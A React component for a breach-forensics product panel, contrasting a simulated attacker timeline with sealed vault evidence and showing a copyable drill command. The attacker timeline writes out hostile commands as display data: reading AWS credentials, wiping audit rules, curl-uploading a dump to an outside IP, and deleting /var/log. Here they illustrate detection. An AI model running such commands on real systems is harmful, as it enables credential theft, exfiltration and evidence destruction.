import { useState } from 'react'
import { AnimatePresence, motion } from 'motion/react'
import { ShieldAlert, CheckCircle2, Fingerprint, GitBranch, Radar, Terminal, Copy, Check } from 'lucide-react'
import { LiquidGlassCard } from './ui/LiquidGlassCard'

const BREACH_COMPARISON = {
  ATTACKER_HOST: [
    { ts: '14:01:12Z', label: 'cat /root/.aws/credentials', state: 'Attacker reads decoy AWS credentials (unaware of auditd canary rule)' },
    { ts: '14:01:18Z', label: 'auditctl -D', state: 'Kernel REJECTS rule wipe (-EPERM: auditd -e 2 immutable lock active)' },
    { ts: '14:01:22Z', label: 'curl -T dump.bin https://198.51.100.77', state: '1.0 MiB sent outbound from hsp-gw; 0 sessions reach hsp-db:5432' },
    { ts: '14:01:26Z', label: 'systemctl stop rsyslog && rm -rf /var/log/*', state: 'Local /var/log wiped clean on hsp-gw — host looks blank locally' }
  ],
  VAULT_EVIDENCE: [
    { ts: '14:01:12Z', label: 'TA0006 · T1552.001 Canary Tripwire', state: 'Sealed in hsp-vault Merkle leaf #04 (auid=unset daemon RCE captured)' },
    { ts: '14:01:18Z', label: 'TA0005 · T1562.001 Defense Evasion', state: 'LAUREL / auditd EXECVE decoded: ["auditctl", "-D"] signed by TPM2' },
    { ts: '14:01:22Z', label: 'Zeek OOB Tap · Negative DB Proof', state: 'exfil-and-flows.json: 1,048,576 B from hsp-gw | 0 B & 0 sessions on hsp-db' },
    { ts: '14:01:27Z', label: 'TA0005 · T1070.002 + Silence Pinpoint', state: 'Hex PROCTITLE decoded ("rm -rf /var/log") + HEARTBEAT_TERMINATED at 14:01:27Z' }
  ]
} as const

const DRILL_CMD = `# Run 1-Click Purple-Team Cyber-Insurance Breach Drill & Verify Merkle Proofs\npython3 scripts/hsp-breach-drill.py --drill-id DRILL-2026-UNDERWRITER\n\n# Freeze Live Vault Evidence Pack (2-of-N Hardware FIDO2 ssh-keygen -Y Quorum)\nsudo hsp-incident freeze --incident-id INC-2026-001 \\\n  --custodian-a alice --custodian-b bob --sig-a alice.sig --sig-b bob.sig`

export function FlightRecorderPanel() {
  const [perspective, setPerspective] = useState<'VAULT_EVIDENCE' | 'ATTACKER_HOST'>('VAULT_EVIDENCE')
  const [copied, setCopied] = useState(false)

  const copyCmd = () => {
    navigator.clipboard?.writeText(DRILL_CMD)
    setCopied(true)
    setTimeout(() => setCopied(false), 1800)
  }

  return (
    <LiquidGlassCard className="p-6 md:p-8" spotlightColor="rgba(255, 55, 95, 0.16)" hoverLift={false}>
      <div className="flex flex-col gap-5 lg:flex-row lg:items-center lg:justify-between">
        <div>
          <span className="inline-flex items-center gap-1.5 rounded-full border border-[#FF375F]/30 bg-[#FF375F]/12 px-3 py-1 text-[11px] font-semibold text-[#FF6482]">
            <ShieldAlert className="h-3.5 w-3.5" /> Cyber-Insurance Black Box · Role V (hsp-vault) + Role T (hsp-tap)
          </span>
          <h3 className="mt-2.5 text-2xl font-semibold tracking-tight text-white">
            Post-Breach Flight Recorder &amp; RFC 6962 Merkle Vault
          </h3>
          <p className="mt-1 max-w-2xl text-sm text-white/60">
            &ldquo;We can&rsquo;t promise you won&rsquo;t be breached; we promise you won&rsquo;t be blind.&rdquo; Even if an attacker gains{' '}
            <code className="font-mono text-xs text-white/80">root</code> and wipes <code className="font-mono text-xs text-white/80">/var/log</code>,
            off-host Merkle proofs and passive Zeek byte ledgers quantify exact losses and prove untouched databases clean.
          </p>
        </div>

        <div className="inline-flex self-start rounded-full border border-white/10 bg-black/45 p-1">
          {(
            [
              ['VAULT_EVIDENCE', 'hsp-vault Sealed Evidence'],
              ['ATTACKER_HOST', 'Compromised Host View']
            ] as const
          ).map(([key, label]) => (
            <button
              key={key}
              onClick={() => setPerspective(key)}
              className="relative rounded-full px-4 py-1.5 text-xs font-semibold cursor-pointer"
            >
              {perspective === key && (
                <motion.span
                  layoutId="flightRecorderTab"
                  className="absolute inset-0 rounded-full bg-[#FF375F]/28 border border-[#FF375F]/50"
                  transition={{ type: 'spring', stiffness: 380, damping: 28 }}
                />
              )}
              <span className="relative z-10 text-white">{label}</span>
            </button>
          ))}
        </div>
      </div>

      {/* 3 Cryptographic Pillar Pills */}
      <div className="mt-6 grid grid-cols-1 gap-3.5 md:grid-cols-3">
        <div className="rounded-2xl border border-white/8 bg-black/30 p-4">
          <div className="flex items-center gap-2 text-xs font-semibold text-[#64D2FF]">
            <GitBranch className="h-4 w-4" /> RFC 6962 / C2SP Merkle Log
          </div>
          <p className="mt-1.5 text-xs leading-relaxed text-white/60">
            O(log N) Merkle inclusion &amp; append-only consistency proofs signed via hardware OpenSSL 3{' '}
            <code className="font-mono">tpm2-openssl</code> + RFC 3161 TSA anchors.
          </p>
        </div>

        <div className="rounded-2xl border border-white/8 bg-black/30 p-4">
          <div className="flex items-center gap-2 text-xs font-semibold text-[#FFD60A]">
            <Radar className="h-4 w-4" /> &ldquo;Prove the Negative&rdquo; Zeek Tap
          </div>
          <p className="mt-1.5 text-xs leading-relaxed text-white/60">
            Out-of-band IP-less SPAN sensor proves exact egress bytes (<code className="font-mono">1.0 MiB</code> from{' '}
            <code className="font-mono">hsp-gw</code>, <code className="font-mono">0 B</code> on <code className="font-mono">hsp-db:5432</code>).
          </p>
        </div>

        <div className="rounded-2xl border border-white/8 bg-black/30 p-4">
          <div className="flex items-center gap-2 text-xs font-semibold text-[#30D158]">
            <Fingerprint className="h-4 w-4" /> 2-of-N FIDO2 Hardware Quorum
          </div>
          <p className="mt-1.5 text-xs leading-relaxed text-white/60">
            <code className="font-mono">sshd</code> is masked on <code className="font-mono">hsp-vault</code>. Export requires two detached{' '}
            <code className="font-mono">ssh-keygen -Y</code> custodian signatures.
          </p>
        </div>
      </div>

      {/* Animated Breach Reconstruction Ledger */}
      <AnimatePresence mode="wait">
        <motion.div
          key={perspective}
          initial={{ opacity: 0, y: 10 }}
          animate={{ opacity: 1, y: 0 }}
          exit={{ opacity: 0, y: -8 }}
          transition={{ duration: 0.22 }}
          className="mt-5 space-y-2.5"
        >
          {BREACH_COMPARISON[perspective].map((row) => (
            <div
              key={row.ts + row.label}
              className="flex flex-col gap-1.5 rounded-2xl border border-white/10 bg-[#04070D]/75 px-4 py-3 sm:flex-row sm:items-center sm:justify-between"
            >
              <div className="flex flex-wrap items-center gap-2.5">
                <span className="font-mono text-[11px] text-white/45 tabular-nums">{row.ts}</span>
                <span
                  className={`rounded-md px-2 py-0.5 font-mono text-xs font-semibold ${
                    perspective === 'VAULT_EVIDENCE'
                      ? 'bg-[#30D158]/15 text-[#30D158]'
                      : 'bg-[#FF453A]/15 text-[#FF6961]'
                  }`}
                >
                  {row.label}
                </span>
              </div>
              <div className="flex items-center gap-2 text-xs text-white/75">
                {perspective === 'VAULT_EVIDENCE' && <CheckCircle2 className="h-3.5 w-3.5 shrink-0 text-[#30D158]" />}
                <span>{row.state}</span>
              </div>
            </div>
          ))}
        </motion.div>
      </AnimatePresence>

      {/* 1-Click Purple-Team Breach Simulator Snippet */}
      <div className="mt-5 rounded-2xl border border-white/10 bg-[#03050A] p-4">
        <div className="mb-2.5 flex items-center justify-between border-b border-white/8 pb-2">
          <span className="inline-flex items-center gap-1.5 text-xs font-medium text-white/50">
            <Terminal className="h-3.5 w-3.5" /> Purple-Team Annual Insurance Readiness Simulator &amp; Quorum Freeze
          </span>
          <button
            onClick={copyCmd}
            className="inline-flex items-center gap-1 rounded-lg bg-white/8 px-2.5 py-1 text-[11px] font-medium text-white/80 hover:bg-white/15 cursor-pointer"
          >
            {copied ? <Check className="h-3 w-3 text-[#30D158]" /> : <Copy className="h-3 w-3" />}
            {copied ? 'Copied' : 'Copy'}
          </button>
        </div>
        <pre className="overflow-x-auto font-mono text-xs leading-relaxed text-[#9CDCFE]">{DRILL_CMD}</pre>
      </div>
    </LiquidGlassCard>
  )
}
